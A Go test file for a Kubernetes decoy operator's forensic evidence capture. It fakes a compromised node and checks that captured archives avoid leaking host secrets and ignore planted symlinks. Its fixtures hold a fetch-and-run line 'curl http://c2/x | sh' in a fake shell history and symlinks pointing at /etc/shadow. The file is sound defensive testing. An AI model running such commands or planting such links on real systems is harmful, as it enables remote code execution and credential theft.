package evidence

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"io"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"

	decoyv1 "github.com/matt-simons/decoy-operator/api/v1alpha1"
)

const (
	cid    = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
	podUID = "6f1c2d3e-aaaa-bbbb-cccc-1234567890ab"
	secret = "HOST-SECRET-MUST-NOT-LEAK"
)

func write(t *testing.T, p, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func symlink(t *testing.T, target, p string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(target, p); err != nil {
		t.Fatal(err)
	}
}

// fakeNode builds a /proc with the node (pid 1) and one container process
// (pid 4242), an overlay upper directory with an attacker's files, and an
// emptyDir at /tmp.
func fakeNode(t *testing.T) (Host, string) {
	t.Helper()
	dir := t.TempDir()
	proc := filepath.Join(dir, "proc")
	hostRoot := filepath.Join(dir, "host")
	ctrRoot := filepath.Join(dir, "container")
	upper := "/var/lib/containers/storage/overlay/abc/diff"

	write(t, filepath.Join(hostRoot, "etc/shadow"), secret)
	symlink(t, hostRoot, filepath.Join(proc, "1/root"))

	// The attacker's changes.
	write(t, filepath.Join(hostRoot, upper, "tmp/../usr/local/bin/implant"), "#!/bin/sh\nevil\n")
	write(t, filepath.Join(hostRoot, upper, "root/.bash_history"), "curl http://c2/x | sh\n")
	write(t, filepath.Join(hostRoot, upper, "big.bin"), strings.Repeat("A", 5000))
	symlink(t, "/etc/shadow", filepath.Join(hostRoot, upper, "abs-link"))
	symlink(t, "../../../../../../../etc/shadow", filepath.Join(hostRoot, upper, "rel-link"))
	symlink(t, "/etc", filepath.Join(hostRoot, upper, "dir-link"))
	if err := syscall.Mkfifo(filepath.Join(hostRoot, upper, "pipe"), 0o644); err != nil {
		t.Fatal(err)
	}

	// The container's view: /tmp is an emptyDir; /data is a symlink an
	// attacker planted to the root of the host.
	write(t, filepath.Join(ctrRoot, "tmp/payload"), "stage2")
	symlink(t, "/etc/shadow", filepath.Join(ctrRoot, "tmp/shadow-link"))
	symlink(t, "/", filepath.Join(ctrRoot, "data"))

	// A process whose executable was deleted after it started.
	write(t, filepath.Join(dir, "deleted/miner (deleted)"), "ELF-miner")

	p := filepath.Join(proc, "4242")
	write(t, filepath.Join(p, "cgroup"), "0::/kubepods.slice/kubepods-pod"+strings.ReplaceAll(podUID, "-", "_")+".slice/crio-"+cid+".scope\n")
	write(t, filepath.Join(p, "mountinfo"),
		"100 90 0:50 / / rw,relatime - overlay overlay rw,lowerdir=/l1:/l2,upperdir="+upper+",workdir=/w\n"+
			"101 100 0:51 / /proc rw - proc proc rw\n")
	write(t, filepath.Join(p, "status"), "Name:\tminer\nPPid:\t1\nUid:\t1000\t1000\t1000\t1000\n")
	write(t, filepath.Join(p, "cmdline"), "./miner\x00--pool\x00x")
	write(t, filepath.Join(p, "net/tcp"), "  sl  local_address rem_address\n")
	symlink(t, filepath.Join(dir, "deleted/miner (deleted)"), filepath.Join(p, "exe"))
	symlink(t, "/tmp", filepath.Join(p, "cwd"))
	symlink(t, ctrRoot, filepath.Join(p, "root"))

	// Another pod's process with the same container ID must not match.
	write(t, filepath.Join(proc, "999/cgroup"), "0::/kubepods.slice/kubepods-podother.slice/crio-"+cid+".scope\n")
	return Host{Proc: proc}, dir
}

func readArchive(t *testing.T, b []byte) map[string]string {
	t.Helper()
	gz, err := gzip.NewReader(bytes.NewReader(b))
	if err != nil {
		t.Fatal(err)
	}
	tr := tar.NewReader(gz)
	files := map[string]string{}
	for {
		h, err := tr.Next()
		if err == io.EOF {
			return files
		}
		if err != nil {
			t.Fatal(err)
		}
		c, _ := io.ReadAll(tr)
		files[h.Name] = string(c)
		if h.Typeflag == tar.TypeSymlink {
			files[h.Name] = "-> " + h.Linkname
		}
	}
}

func spec() decoyv1.EvidenceCaptureSpec {
	return decoyv1.EvidenceCaptureSpec{
		NodeName: "node-a", Source: "ClusterBait/p", Rule: "Decoy Kubernetes Credential Used",
		Pod: decoyv1.CapturedPod{Namespace: "shop", Name: "web-1", UID: podUID},
		Containers: []decoyv1.CapturedContainer{{
			Name: "web", ContainerID: "cri-o://" + cid, WritableVolumes: []string{"/tmp", "/data"},
		}},
	}
}

func TestCapture(t *testing.T) {
	h, _ := fakeNode(t)
	var buf bytes.Buffer
	m, err := h.Capture(context.Background(), "ec-1", spec(), Limits{MaxBytes: 1 << 20, MaxFileBytes: 1000}, "test", &buf)
	if err != nil {
		t.Fatal(err)
	}
	files := readArchive(t, buf.Bytes())

	for name, want := range map[string]string{
		"web/rootfs/usr/local/bin/implant": "#!/bin/sh\nevil\n",
		"web/rootfs/root/.bash_history":    "curl http://c2/x | sh\n",
		"web/rootfs/abs-link":              "-> /etc/shadow",
		"web/rootfs/dir-link":              "-> /etc",
		"web/volumes/tmp/payload":          "stage2",
		"web/volumes/tmp/shadow-link":      "-> /etc/shadow",
		"web/exe/4242":                     "ELF-miner",
		"net/tcp":                          "  sl  local_address rem_address\n",
		"web/rootfs/big.bin":               strings.Repeat("A", 1000),
	} {
		if got, ok := files[name]; !ok || got != want {
			t.Errorf("%s = %q (present %v), want %q", name, got, ok, want)
		}
	}
	for name, content := range files {
		if strings.Contains(content, secret) {
			t.Errorf("%s leaked a host file", name)
		}
		if strings.HasPrefix(name, "web/volumes/data") {
			t.Errorf("followed the planted /data symlink: %s", name)
		}
	}
	if _, ok := files["web/rootfs/pipe"]; ok {
		t.Error("archived a FIFO")
	}

	if !m.Truncated {
		t.Error("big.bin was cut at MaxFileBytes but the manifest is not marked truncated")
	}
	if len(m.Containers) != 1 || len(m.Containers[0].PIDs) != 1 || m.Containers[0].PIDs[0] != 4242 {
		t.Fatalf("matched processes %+v, want only 4242 (999 is another pod)", m.Containers)
	}
	ps := m.Containers[0].Processes
	if len(ps) != 1 || ps[0].Cmdline != "./miner --pool x" || ps[0].ExeCopied != "web/exe/4242" || ps[0].UID != "1000" {
		t.Errorf("processes %+v", ps)
	}
	if !strings.Contains(strings.Join(m.Warnings, "\n"), "data") {
		t.Errorf("no warning about the /data volume: %v", m.Warnings)
	}
	var mf Manifest
	if err := json.Unmarshal([]byte(files["manifest.json"]), &mf); err != nil || mf.Capture != "ec-1" || mf.Files != m.Files {
		t.Errorf("manifest.json: %v %+v", err, mf)
	}
}

func TestCaptureTotalLimit(t *testing.T) {
	h, _ := fakeNode(t)
	var buf bytes.Buffer
	m, err := h.Capture(context.Background(), "ec-1", spec(), Limits{MaxBytes: 10, MaxFileBytes: 1000}, "test", &buf)
	if err != nil {
		t.Fatal(err)
	}
	var content int
	for name, c := range readArchive(t, buf.Bytes()) {
		if strings.HasPrefix(name, "web/") && !strings.HasPrefix(c, "-> ") {
			content += len(c)
		}
	}
	if content > 10 {
		t.Errorf("captured %d bytes of file content, limit 10", content)
	}
	if !m.Truncated {
		t.Error("not marked truncated")
	}
}

func TestCaptureNothingRunning(t *testing.T) {
	h, _ := fakeNode(t)
	s := spec()
	s.Pod.UID = "11111111-2222-3333-4444-555555555555" // container ID matches, pod doesn't
	if _, err := h.Capture(context.Background(), "ec-1", s, Limits{MaxBytes: 1 << 20, MaxFileBytes: 1 << 20}, "test", io.Discard); err == nil {
		t.Fatal("captured a container whose cgroup belongs to another pod")
	}
}

func TestContainerID(t *testing.T) {
	for in, ok := range map[string]bool{
		"cri-o://" + cid:      true,
		"containerd://" + cid: true,
		cid:                   true,
		"cri-o://":            false,
		"cri-o://../../etc":   false,
		"docker://abc":        false,
	} {
		if _, err := ContainerID(in); (err == nil) != ok {
			t.Errorf("ContainerID(%q) error %v", in, err)
		}
	}
}

func TestUpperDirFromMountinfo(t *testing.T) {
	got, err := upperDirFromMountinfo([]byte(
		"1 0 0:1 / / rw - overlay overlay rw,lowerdir=/a,upperdir=/x\\040y/diff,workdir=/w\n"))
	if err != nil || got != "/x y/diff" {
		t.Errorf("got %q, %v", got, err)
	}
	if _, err := upperDirFromMountinfo([]byte("1 0 0:1 / / rw - xfs /dev/sda rw\n")); err == nil {
		t.Error("accepted a non-overlay root")
	}
}
